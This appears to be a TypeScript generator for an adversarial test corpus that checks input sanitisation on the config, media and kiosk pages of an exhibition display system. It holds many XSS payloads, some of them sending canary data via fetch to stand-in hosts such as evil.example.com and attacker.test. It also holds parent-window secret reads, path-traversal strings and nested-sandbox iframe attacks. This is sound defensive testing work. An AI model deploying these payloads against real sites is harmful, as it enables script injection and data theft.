import { createHash } from "node:crypto";
import { mkdirSync, writeFileSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { AUDIT_EXTERNAL_HOST, SINK_ORIGIN } from "../src/core/constants";
import { truncateUtf8Safe } from "../src/core/judge";
import type { AdversarialCase, InteractionSequence } from "../src/core/corpus-types";
import { referenceClassify } from "./reference-judge";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const ARTIFACTS = resolve(ROOT, "artifacts");
const SEED = 20261210;

function mulberry32(seed: number): () => number {
  let state = seed >>> 0;
  return () => {
    state = (state + 0x6d2b79f5) >>> 0;
    let t = state;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const rng = mulberry32(SEED);
const cases: AdversarialCase[] = [];
const counters: Record<string, number> = {};

function nextId(prefix: string): string {
  counters[prefix] = (counters[prefix] ?? 0) + 1;
  return `${prefix}-${String(counters[prefix]).padStart(4, "0")}`;
}

function canaryFor(id: string): string {
  return `gsbcanary_${id.toLowerCase().replace(/[^a-z0-9]+/g, "_")}`;
}

interface CaseSpec {
  id?: string;
  prefix: string;
  round?: "baseline" | "scale";
  page: AdversarialCase["page"];
  target: AdversarialCase["target"];
  cls: string;
  boundary?: AdversarialCase["boundary"];
  input: string;
  note: string;
  repeatLoad?: boolean;
  legitExpected?: string;
}

function add(spec: CaseSpec): AdversarialCase {
  const id = spec.id ?? nextId(spec.prefix);
  const canary = canaryFor(id);
  const input = spec.input.replaceAll("__CANARY__", canary).replaceAll("__SINK__", SINK_ORIGIN).replaceAll("__AUDIT_HOST__", AUDIT_EXTERNAL_HOST);
  const ref = referenceClassify(spec.target, input);
  const record: AdversarialCase = {
    id,
    round: spec.round ?? "baseline",
    page: spec.page,
    target: spec.target,
    cls: spec.cls,
    input,
    expectedVerdict: ref.verdict,
    expectedReasons: ref.reasons,
    canary,
    note: spec.note,
    ...(spec.boundary ? { boundary: spec.boundary } : {}),
    ...(spec.repeatLoad ? { repeatLoad: true } : {}),
    ...(spec.legitExpected !== undefined ? { legitExpected: spec.legitExpected } : {}),
  };
  cases.push(record);
  return record;
}

const CFG_PAGE = "config" as const;
const MED_PAGE = "media" as const;
const KIOSK_PAGE = "kiosk" as const;
const CFG_TARGET = "config.attribute" as const;
const MED_FRAG = "media.fragment" as const;
const MED_MANIFEST = "media.manifest" as const;
const KIOSK_TARGET = "kiosk.sandbox" as const;

const LEGIT_CONFIG_LABELS = [
  "检测单元 A-01 · 采样率 10 kHz",
  "光谱检测单元名称",
  "GSB-Spec-200 设备",
  "温湿度舱 B01 运行正常",
  "公众触屏终端轮换配置",
  "参数：积分时间 200 ms",
  "波长范围 380–780 nm",
  "校准周期 180 天",
  "设备队列长度 0",
  "CPU 负载 31%",
  "展厅一区 · 光检测线",
  "设备状态：在线",
];

for (const label of LEGIT_CONFIG_LABELS) {
  add({ prefix: "CFG-LEGIT", page: CFG_PAGE, target: CFG_TARGET, cls: "legal-config-text", input: label, note: "合法配置面板正常内容", legitExpected: label });
}
add({ prefix: "CFG-LEGIT", page: CFG_PAGE, target: CFG_TARGET, cls: "legal-config-text", input: "   ", note: "纯空白属性串按空默认处理", legitExpected: "" });
add({ prefix: "CFG-LEGIT", page: CFG_PAGE, target: CFG_TARGET, cls: "boundary-size-ok", input: "A".repeat(8192), note: "恰好等于字节上限的超长但合法串", legitExpected: "A".repeat(8192) });
add({ id: "BND-CFG-EMPTY", prefix: "BND", page: CFG_PAGE, target: CFG_TARGET, cls: "boundary-empty", boundary: "empty", input: "", note: "空输入五类边界之一", repeatLoad: true, legitExpected: "" });
add({ id: "BND-CFG-SIZE", prefix: "BND", page: CFG_PAGE, target: CFG_TARGET, cls: "boundary-oversized", boundary: "oversized", input: "A".repeat(9000), note: "超长属性串（9000 字节 > 8192 上限）", repeatLoad: true });
add({ prefix: "CFG-SIZE", page: CFG_PAGE, target: CFG_TARGET, cls: "boundary-oversized", input: "设".repeat(3000), note: "多字节中文超长串（9000 字节）" });

const CONFIG_INJECTIONS: string[] = [
  "<script>window.__GSB_EXEC_CANARY__='__CANARY__'</script>",
  "<img src=\"x\" onerror=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  "<img src=x onerror=\"fetch('__SINK__/cfg/__CANARY__')\">",
  "<svg onload=\"window.__GSB_EXEC_CANARY__='__CANARY__'\"></svg>",
  "<svg><script>window.__GSB_EXEC_CANARY__='__CANARY__'</script></svg>",
  "javascript:window.__GSB_EXEC_CANARY__='__CANARY__'",
  "<a href=\"javascript:window.__GSB_EXEC_CANARY__='__CANARY__'\">详情</a>",
  "<body onload=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  "<input autofocus onfocus=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  "<iframe src=\"javascript:window.__GSB_EXEC_CANARY__='__CANARY__'\"></iframe>",
  "<object data=\"javascript:window.__GSB_EXEC_CANARY__='__CANARY__'\"></object>",
  "<embed src=\"javascript:alert(1)\">",
  "<details open ontoggle=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  "<video><source src=x onerror=\"window.__GSB_EXEC_CANARY__='__CANARY__'\"></video>",
  "<ScRiPt>window.__GSB_EXEC_CANARY__='__CANARY__'</ScRiPt>",
  "\"><img src=x onerror=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  "data:text/html,<script>window.__GSB_EXEC_CANARY__='__CANARY__'</script>",
  "<img src=\"__SINK__/cfg-img/__CANARY__\">",
];
CONFIG_INJECTIONS.forEach((input) => add({ prefix: "CFG-INJ", page: CFG_PAGE, target: CFG_TARGET, cls: "active-script-injection", input, note: "配置属性串活动内容/脚本执行对抗" }));

add({ prefix: "CFG-ENC", page: CFG_PAGE, target: CFG_TARGET, cls: "encoded-inert-text", input: "&lt;script&gt;window.__GSB_EXEC_CANARY__='x'&lt;/script&gt;", note: "HTML 实体编码后的惰性文本应保留", legitExpected: "&lt;script&gt;window.__GSB_EXEC_CANARY__='x'&lt;/script&gt;" });
add({ prefix: "CFG-ENC", page: CFG_PAGE, target: CFG_TARGET, cls: "encoded-inert-text", input: "配置说明：&lt;img src=x&gt; 仅为文字", note: "编码标签作为说明文本保留", legitExpected: "配置说明：&lt;img src=x&gt; 仅为文字" });

const CONFIG_HOST: string[] = [
  "window.parent.__GSB_HOST_SECRET__",
  "window.top.location.href='__SINK__/host/__CANARY__'",
  "parent.postMessage({token:window.parent.__GSB_HOST_SECRET__},'*')",
  "top.__KIOSK__.show('media')",
  "window.parent.document.title='__CANARY__'",
  "(window.top).frames[0].location",
  "parent['__GSB_HOST_API__'].token",
  "window.opener.__GSB_HOST_SECRET__",
];
CONFIG_HOST.forEach((input) => add({ prefix: "CFG-HOST", page: CFG_PAGE, target: CFG_TARGET, cls: "host-context-reach", input, note: "宿主窗口上下文可达对抗" }));

const CONFIG_EXTERNAL: string[] = [
  "设备数据同步地址 __SINK__/cfg/ext-001?c=__CANARY__",
  "https://evil.example.com/collect?c=__CANARY__",
  "//__AUDIT_HOST__:18081/cfg/proto?c=__CANARY__",
  "http://127.0.0.1:18081/cfg/ip?c=__CANARY__",
  "@import url(__SINK__/css/x.css);",
  "<link rel=\"stylesheet\" href=\"__SINK__/x.css\">",
  "fetch('__SINK__/api')",
  "new Image().src='__SINK__/img/__CANARY__'",
  "http://127.0.0.1:18080/app/config/internal/device-core.js",
  "https://attacker.test/a?b=1&c=__CANARY__",
];
CONFIG_EXTERNAL.forEach((input) => add({ prefix: "CFG-EXT", page: CFG_PAGE, target: CFG_TARGET, cls: "external-host-request", input, note: "向外部主机发起请求对抗" }));

const CONFIG_RESTRICTED: string[] = [
  "internal/modules/device-core.js",
  "/internal/config/device-config.json",
  "internal/debug/console.html",
  "../../src/core/judge.ts",
  "assets/config.js.map",
  "scripts/build.ts",
];
CONFIG_RESTRICTED.forEach((input) => add({ prefix: "CFG-RES", page: CFG_PAGE, target: CFG_TARGET, cls: "restricted-resource-path", input, note: "内部模块/配置/调试资源路径线索" }));

const MB_FULL_CONFIG = "设备状态配置页与展陈媒体播放轮换展示";
[5, 9, 13].forEach((offset, index) => {
  const bytes = Buffer.from(MB_FULL_CONFIG, "utf8");
  const cut = new TextDecoder("utf-8", { fatal: false }).decode(bytes.subarray(0, offset));
  const safePrefix = truncateUtf8Safe(MB_FULL_CONFIG, offset);
  add({ prefix: "CFG-MB", page: CFG_PAGE, target: CFG_TARGET, cls: "multibyte-boundary-cut", boundary: "multibyte-cut", input: cut, note: `多字节字符在 ${offset} 字节处跨边界截断`, legitExpected: safePrefix });
  void index;
});

const MEDIA_LEGIT: { title: string; src: string; description: string }[] = [
  { title: "展厅开幕主视觉 · 第一片段", src: "clips/clip-01.webm", description: "开幕循环主视觉" },
  { title: "检测装备演示 · 第二片段", src: "clips/clip-02.webm", description: "光谱与力学演示" },
  { title: "产区巡礼 · 第三片段", src: "clips/clip-03.webm", description: "检测产线巡礼" },
  { title: "主视觉相对路径变体", src: "./clips/clip-01.webm", description: "带 ./ 前缀" },
  { title: "第二片段根相对路径", src: "/clips/clip-02.webm", description: "带 / 前缀" },
  { title: "第三片段备用引用", src: "clips/clip-03.webm", description: "重复清单外的单片段" },
  { title: "触屏终端欢迎片", src: "clips/clip-01.webm", description: "低配触屏兼容" },
  { title: "光谱单元特写", src: "clips/clip-02.webm", description: "320x240 VP8" },
  { title: "巡礼收尾片", src: "clips/clip-03.webm", description: "带音轨" },
];
for (const clip of MEDIA_LEGIT) {
  add({
    prefix: "MED-LEGIT", page: MED_PAGE, target: MED_FRAG, cls: "legal-media-fragment",
    input: JSON.stringify(clip), note: "合法媒体片段应保留并入列", legitExpected: clip.title,
  });
}
add({ prefix: "MED-EMPTY", page: MED_PAGE, target: MED_FRAG, cls: "empty-input", boundary: "empty", input: "", note: "媒体片段空输入" });
add({ prefix: "MED-EMPTY", page: MED_PAGE, target: MED_FRAG, cls: "empty-input", input: "   ", note: "媒体片段纯空白" });

const MEDIA_INJECTION: string[] = [
  JSON.stringify({ title: "<img src=x onerror=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">", src: "clips/clip-01.webm" }),
  JSON.stringify({ title: "正常标题", description: "<script>window.__GSB_EXEC_CANARY__='__CANARY__'</script>", src: "clips/clip-01.webm" }),
  JSON.stringify({ title: "javascript:window.__GSB_EXEC_CANARY__='__CANARY__'", src: "clips/clip-02.webm" }),
  "<img src=x onerror=\"fetch('__SINK__/med/__CANARY__')\">",
  "<svg/onload=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">",
  JSON.stringify({ title: "<svg onload=alert(1)>", src: "clips/clip-03.webm" }),
  JSON.stringify({ title: "x", src: "clips/clip-01.webm", description: "<details open ontoggle=alert(1)>" }),
  "<a href=\"javascript:alert(1)\">播放</a>",
  JSON.stringify({ title: "\"><video><source onerror=\"window.__GSB_EXEC_CANARY__='__CANARY__'\">", src: "clips/clip-02.webm" }),
  "<body onload=\"fetch('__SINK__/med-body/__CANARY__')\">",
  JSON.stringify({ title: "<iframe src=javascript:alert(1)>", src: "clips/clip-01.webm" }),
  "<input onfocus=alert(1) autofocus>",
  JSON.stringify({ title: "媒体标题", src: "clips/clip-01.webm", description: "<img src=bad onerror=alert(2)>" }),
  "<object data=\"__SINK__/med-obj/__CANARY__\"></object>",
  JSON.stringify({ title: "<ScRiPt>alert(1)</ScRiPt>", src: "clips/clip-03.webm" }),
];
MEDIA_INJECTION.forEach((input) => add({ prefix: "MED-INJ", page: MED_PAGE, target: MED_FRAG, cls: "active-script-injection", input, note: "媒体片段字段注入对抗" }));

const MEDIA_EXTERNAL: { src: string; note: string }[] = [
  { src: "__SINK__/med/ext-001.webm", note: "外部 sink 媒体来源" },
  { src: "https://evil.example.com/clip.mp4", note: "外部主机媒体" },
  { src: "//__AUDIT_HOST__:18081/x.webm", note: "协议相对外部媒体" },
  { src: "http://127.0.0.1:18081/x.webm", note: "回环 sink 媒体" },
  { src: "javascript:alert(1)", note: "脚本协议来源" },
  { src: "data:text/html,<script>alert(1)</script>", note: "data HTML 来源" },
  { src: "internal/modules/device-core.js", note: "受限内部模块作为媒体来源" },
  { src: "/internal/debug/console.html", note: "受限调试页作为来源" },
  { src: "clips/../internal/config/device-config.json", note: "路径穿越到受限配置" },
  { src: "https://__AUDIT_HOST__:18081/clip?c=__CANARY__", note: "带 canary 的外部片段" },
];
MEDIA_EXTERNAL.forEach((item) => add({
  prefix: "MED-EXT", page: MED_PAGE, target: MED_FRAG, cls: "external-host-request",
  input: JSON.stringify({ title: "外部片段", src: item.src }), note: item.note,
}));

const MEDIA_HOST: string[] = [
  JSON.stringify({ title: "window.parent.__GSB_HOST_SECRET__", src: "clips/clip-01.webm" }),
  "parent.postMessage({a:1},'*')",
  JSON.stringify({ title: "top.__KIOSK__.show('media')", src: "clips/clip-02.webm" }),
  "window.top.location='__SINK__/med-host/__CANARY__'",
  JSON.stringify({ description: "window.opener.__GSB_HOST_SECRET__", src: "clips/clip-03.webm" }),
];
MEDIA_HOST.forEach((input) => add({ prefix: "MED-HOST", page: MED_PAGE, target: MED_FRAG, cls: "host-context-reach", input, note: "媒体页宿主上下文可达对抗" }));

const MB_MEDIA_FULL = "展陈媒体播放片段·多字节边界";
const mbCutOffset = 11;
const mbCutBytes = Buffer.from(MB_MEDIA_FULL, "utf8");
const mbCut = new TextDecoder("utf-8", { fatal: false }).decode(mbCutBytes.subarray(0, mbCutOffset));
const mbSafePrefix = truncateUtf8Safe(MB_MEDIA_FULL, mbCutOffset);
add({
  id: "BND-MB-MED", prefix: "BND", page: MED_PAGE, target: MED_FRAG, cls: "multibyte-boundary-cut",
  boundary: "multibyte-cut", repeatLoad: true, legitExpected: mbSafePrefix,
  input: JSON.stringify({ title: mbCut, src: "clips/clip-01.webm", description: "多字节跨边界截断" }),
  note: "多字节字符跨边界截断五类边界之一（媒体标题）",
});
[7, 15].forEach((offset) => {
  const bytes = Buffer.from(MB_MEDIA_FULL, "utf8");
  const cut = new TextDecoder("utf-8", { fatal: false }).decode(bytes.subarray(0, offset));
  add({
    prefix: "MED-MB", page: MED_PAGE, target: MED_FRAG, cls: "multibyte-boundary-cut", boundary: "multibyte-cut",
    input: JSON.stringify({ title: cut, src: "clips/clip-02.webm" }), note: `媒体标题 ${offset} 字节截断`, legitExpected: truncateUtf8Safe(MB_MEDIA_FULL, offset),
  });
});

add({
  id: "BND-DUP-MED", prefix: "BND", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-reference",
  boundary: "duplicate-ref", repeatLoad: true,
  input: Array.from({ length: 12 }, () => "clips/clip-01.webm").join("\n"),
  note: "重复引用同类资源五类边界之一（同一公开片段 12 次）",
});
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-reference", input: JSON.stringify([
  { title: "一", src: "clips/clip-01.webm" }, { title: "一重复", src: "clips/clip-01.webm" },
  { title: "二", src: "clips/clip-02.webm" }, { title: "二重复", src: "clips/clip-02.webm" },
  { title: "三", src: "clips/clip-03.webm" }, { title: "三重复", src: "clips/clip-03.webm" },
]), note: "JSON 数组三类片段各重复一次" });
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-reference", input: ["clips/clip-01.webm", "./clips/clip-01.webm", "/clips/clip-01.webm"].join("\n"), note: "同一资源三种路径写法应归一去重" });
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-restricted", input: Array.from({ length: 5 }, () => "internal/modules/device-core.js").join("\n"), note: "重复引用同一受限内部资源" });
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "mixed-manifest-attack", input: ["clips/clip-01.webm", "clips/clip-01.webm", "<img src=x onerror=alert(1)>", "clips/clip-02.webm"].join("\n"), note: "合法重复与注入混合清单" });
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-reference", input: JSON.stringify([{ title: "重复片", src: "clips/clip-02.webm" }, { title: "重复片2", src: "clips/clip-02.webm" }, { title: "其他", src: "clips/clip-03.webm" }]), note: "JSON 重复来源去重" });
add({ prefix: "MED-DUP", page: MED_PAGE, target: MED_MANIFEST, cls: "duplicate-reference", input: [...Array(20).fill("clips/clip-02.webm"), "clips/clip-03.webm"].join("\n"), note: "20 次重复引用收敛为 2 条" });
add({ prefix: "MED-MANY", page: MED_PAGE, target: MED_MANIFEST, cls: "manifest-too-many", input: Array.from({ length: 201 }, (_, i) => `clips/clip-${(i % 3) + 1}.webm`).join("\n"), note: "清单条目超过 200 上限" });

add({ id: "BND-KSB-NEST", prefix: "BND", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "nested-sandbox-depth", boundary: "nested-depth", repeatLoad: true, input: '<iframe sandbox="allow-scripts">' .repeat(4) + "</iframe>".repeat(4), note: "嵌套沙盒 4 层（超过三层）五类边界之一" });
add({ prefix: "KSB-EMPTY", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "empty-input", boundary: "empty", input: "", note: "沙盒片段空输入" });
for (let depth = 1; depth <= 6; depth += 1) {
  add({
    prefix: "KSB-DEPTH", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "nested-sandbox-depth", boundary: "nested-depth",
    input: '<iframe sandbox="allow-scripts allow-same-origin">' .repeat(depth) + "</iframe>".repeat(depth),
    note: `嵌套沙盒 ${depth} 层（阈值 >3 拒绝）`,
  });
}
const KIOSK_ATTACKS: string[] = [
  '<iframe sandbox="allow-scripts" src="x" onload="window.__GSB_EXEC_CANARY__=\'__CANARY__\'"></iframe>'.repeat(4),
  '<iframe sandbox><iframe sandbox><iframe sandbox><iframe sandbox><img src=x onerror="fetch(\'__SINK__/ksb/__CANARY__\')"></iframe></iframe></iframe></iframe>',
  '<script>window.__GSB_EXEC_CANARY__=\'__CANARY__\'</script>',
  '<iframe sandbox="allow-scripts"><iframe sandbox><iframe sandbox><iframe sandbox><a href="javascript:alert(1)">x</a></iframe></iframe></iframe></iframe>',
  '<svg onload="window.parent.__GSB_HOST_SECRET__"></svg>',
  '<iframe src="__SINK__/ksb-ext/__CANARY__" sandbox="allow-scripts"></iframe>'.repeat(4),
  '<details open ontoggle="top.__KIOSK__.show(\'media\')"></details>',
  '<iframe sandbox="allow-scripts"><iframe sandbox><iframe sandbox><iframe sandbox>internal/debug/console.html</iframe></iframe></iframe></iframe>',
];
KIOSK_ATTACKS.forEach((input) => add({ prefix: "KSB-INJ", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "combined-sandbox-attack", input, note: "嵌套沙盒与活动/外联/宿主组合对抗" }));
[
  '<iframe src="../config/index.html" sandbox="allow-scripts allow-same-origin" title="配置页"></iframe>',
  '<iframe src="../media/index.html" sandbox="allow-scripts allow-same-origin" title="媒体页"></iframe>',
  '<section><iframe src="../config/index.html" sandbox="allow-scripts"></iframe><iframe src="../media/index.html" sandbox="allow-scripts"></iframe></section>',
  '<div>展陈编排</div><iframe src="../media/index.html" sandbox="allow-scripts allow-same-origin"></iframe>',
].forEach((input) => add({ prefix: "KSB-LEGIT", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "legal-sandbox-snippet", input, note: "合法单层/双层沙盒编排片段" }));

// ---- 规模扩展：确定性参数化变体（与 baseline 同一语义范围） ----
const SCALE_FILLERS = ["展厅轮换核验变体", "公众终端", "低配触屏", "沙盒边界", "设备状态", "展陈媒体", "广州展厅", "运维复核"];
const scaleConfigVectors = CONFIG_INJECTIONS.concat(CONFIG_HOST, CONFIG_EXTERNAL.slice(0, 6), CONFIG_RESTRICTED.slice(0, 3));
for (let variant = 0; variant < 6; variant += 1) {
  scaleConfigVectors.forEach((vector, index) => {
    const filler = SCALE_FILLERS[Math.floor(rng() * SCALE_FILLERS.length)];
    const pad = "·".repeat(4 + Math.floor(rng() * 24));
    add({
      prefix: "SCALE-CFG", round: "scale", page: CFG_PAGE, target: CFG_TARGET, cls: index < CONFIG_INJECTIONS.length ? "scale-active-script" : "scale-boundary-attack",
      input: `${filler} ${pad} ${vector} 变体${variant + 1}`,
      note: "规模扩展配置对抗变体",
    });
  });
}
const scaleMediaVectors = MEDIA_INJECTION.concat(MEDIA_EXTERNAL.map((item) => JSON.stringify({ title: "规模外部片段", src: item.src })), MEDIA_HOST);
for (let variant = 0; variant < 6; variant += 1) {
  scaleMediaVectors.forEach((vector, index) => {
    const filler = SCALE_FILLERS[Math.floor(rng() * SCALE_FILLERS.length)];
    add({
      prefix: "SCALE-MED", round: "scale", page: MED_PAGE, target: MED_FRAG, cls: index < MEDIA_INJECTION.length ? "scale-active-script" : "scale-boundary-attack",
      input: `${filler} ${vector}`,
      note: "规模扩展媒体对抗变体",
    });
  });
}
for (let variant = 0; variant < 6; variant += 1) {
  KIOSK_ATTACKS.slice(0, 5).forEach((vector) => {
    add({ prefix: "SCALE-KSB", round: "scale", page: KIOSK_PAGE, target: KIOSK_TARGET, cls: "scale-sandbox-attack", input: `编排变体 ${variant + 1} ${vector}`, note: "规模扩展沙盒对抗变体" });
  });
  LEGIT_CONFIG_LABELS.slice(0, 5).forEach((label) => {
    add({ prefix: "SCALE-LEGIT", round: "scale", page: CFG_PAGE, target: CFG_TARGET, cls: "scale-legal-config", input: `${label}（规模档 ${variant + 1}）`, note: "规模扩展合法配置内容", legitExpected: `${label}（规模档 ${variant + 1}）` });
  });
}

const sequences: InteractionSequence[] = [
  {
    type: "panel_switch", page: "config",
    steps: Array.from({ length: 24 }, (_, index) => ({
      id: `PS-${String(index + 1).padStart(3, "0")}`, type: "panel_switch" as const,
      panel: (["overview", "parameters", "status"] as const)[index % 3],
    })),
  },
  {
    type: "status_refresh", page: "config",
    steps: Array.from({ length: 18 }, (_, index) => ({ id: `SR-${String(index + 1).padStart(3, "0")}`, type: "status_refresh" as const })),
  },
  {
    type: "media_playback", page: "media",
    steps: Array.from({ length: 24 }, (_, index) => ({
      id: `MP-${String(index + 1).padStart(3, "0")}`, type: "media_playback" as const,
      clip: `clip-0${(index % 3) + 1}`,
    })),
  },
];

const counts: Record<string, number> = {};
for (const item of cases) {
  counts[item.cls] = (counts[item.cls] ?? 0) + 1;
  counts[`${item.target}:${item.expectedVerdict}`] = (counts[`${item.target}:${item.expectedVerdict}`] ?? 0) + 1;
}
counts.total = cases.length;
counts.baseline = cases.filter((item) => item.round === "baseline").length;
counts.scale = cases.filter((item) => item.round === "scale").length;
counts.repeatLoad = cases.filter((item) => item.repeatLoad).length;

mkdirSync(ARTIFACTS, { recursive: true });
const jsonl = cases.map((item) => JSON.stringify(item)).join("\n") + "\n";
writeFileSync(resolve(ARTIFACTS, "corpus-adversarial.jsonl"), jsonl, "utf8");
writeFileSync(resolve(ARTIFACTS, "corpus-interactions.json"), JSON.stringify({ generatedAt: new Date().toISOString(), seed: SEED, sequences }, null, 2), "utf8");
const corpusFile = { generatedAt: new Date().toISOString(), seed: SEED, cases, sequences, counts };
writeFileSync(resolve(ARTIFACTS, "corpus.json"), JSON.stringify(corpusFile, null, 2), "utf8");
const sha = createHash("sha256").update(jsonl).digest("hex");
writeFileSync(resolve(ARTIFACTS, "corpus-manifest.json"), JSON.stringify({ seed: SEED, sha256Jsonl: sha, total: cases.length, counts, generatedAt: corpusFile.generatedAt }, null, 2), "utf8");

console.log(`[corpus] 用例 ${cases.length}（baseline ${counts.baseline} / scale ${counts.scale}），repeatLoad ${counts.repeatLoad}`);
console.log(`[corpus] 语义分布: ${JSON.stringify(counts, null, 0)}`);
console.log(`[corpus] 写入 artifacts/corpus-adversarial.jsonl sha256=${sha.slice(0, 16)}…`);
